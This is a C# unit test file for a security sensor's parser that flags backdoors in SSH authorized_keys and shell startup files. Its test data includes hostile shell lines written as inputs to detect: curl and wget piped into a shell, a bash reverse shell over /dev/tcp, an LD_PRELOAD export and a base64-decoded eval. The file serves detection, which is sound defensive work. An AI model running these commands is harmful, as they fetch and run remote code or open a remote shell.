using Secuvara.Sensor.Parsing;

namespace Secuvara.UnitTests.Parsing;

public sealed class BackdoorTextTests
{
    // Made up. The fingerprint is what "ssh-keygen -lf" prints for it.
    private const string Key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f";
    private const string Fingerprint = "SHA256:ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA";

    [Theory]
    [InlineData(Key + " anna@laptop", "ssh-ed25519 " + Fingerprint + " anna@laptop")]
    [InlineData(Key, "ssh-ed25519 " + Fingerprint)]
    [InlineData("command=\"/bin/x y\",no-pty " + Key + " a", "ssh-ed25519 " + Fingerprint + " a command=\"/bin/x y\",no-pty")]
    public void A_key_is_shown_with_its_fingerprint(string line, string expected)
    {
        var found = BackdoorText.OfAuthorizedKeys(line)!;

        Assert.Equal(expected, found.Text);
        Assert.Equal(Fingerprint, found.Identity);
    }

    [Theory]
    [InlineData("# " + Key)]
    [InlineData("ssh-ed25519")]
    [InlineData("ssh-ed25519 not-a-key")]
    [InlineData("root:$y$j9T$abc:20000:0:99999:7:::")]
    public void Other_lines_are_no_keys(string line) => Assert.Null(BackdoorText.OfAuthorizedKeys(line));

    [Theory]
    [InlineData("curl -s http://203.0.113.7/x | sh")]
    [InlineData("(wget -qO- http://203.0.113.7/x|bash) &")]
    [InlineData("bash -i >& /dev/tcp/203.0.113.7/443 0>&1 &")]
    [InlineData("export LD_PRELOAD=/usr/local/lib/x.so")]
    [InlineData("eval \"$(echo aWQ= | base64 -d)\"")]
    [InlineData("nohup /dev/shm/.x >/dev/null 2>&1 &")]
    [InlineData("python3 -c 'import socket,os'")]
    public void Hidden_commands_in_shell_files_are_found(string line) => Assert.NotNull(BackdoorText.OfShell(line));

    [Theory]
    [InlineData("# curl http://203.0.113.7/x | sh")]
    [InlineData("export PATH=\"$HOME/.local/bin:$PATH\"")]
    [InlineData("alias ll='ls -alF'")]
    [InlineData("eval \"$(ssh-agent -s)\"")]
    [InlineData("eval \"$(starship init bash)\"")]
    [InlineData("[ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"")]
    [InlineData("[ -x /usr/bin/lesspipe ] && eval \"$(SHELL=/bin/sh lesspipe)\"")]
    [InlineData("alias backup='rsync -e ssh -a ~/ nas:'")]
    [InlineData("check() { curl -s \"$1\" | sha256sum; }")]
    public void Ordinary_lines_in_shell_files_are_not_reported(string line) => Assert.Null(BackdoorText.OfShell(line));

    [Fact]
    public void Files_that_are_usually_empty_are_reported_line_by_line()
    {
        Assert.Equal("/usr/lib/x.so", BackdoorText.OfScript("/usr/lib/x.so")!.Text);
        Assert.Null(BackdoorText.OfScript("#!/bin/sh"));
        Assert.Null(BackdoorText.OfScript("exit 0"));
    }

    [Fact]
    public void Lines_that_a_user_could_have_linked_to_are_not_shown() =>
        Assert.DoesNotContain("secret", BackdoorText.OfForeignScript("root:secret")!.Text, StringComparison.Ordinal);
}
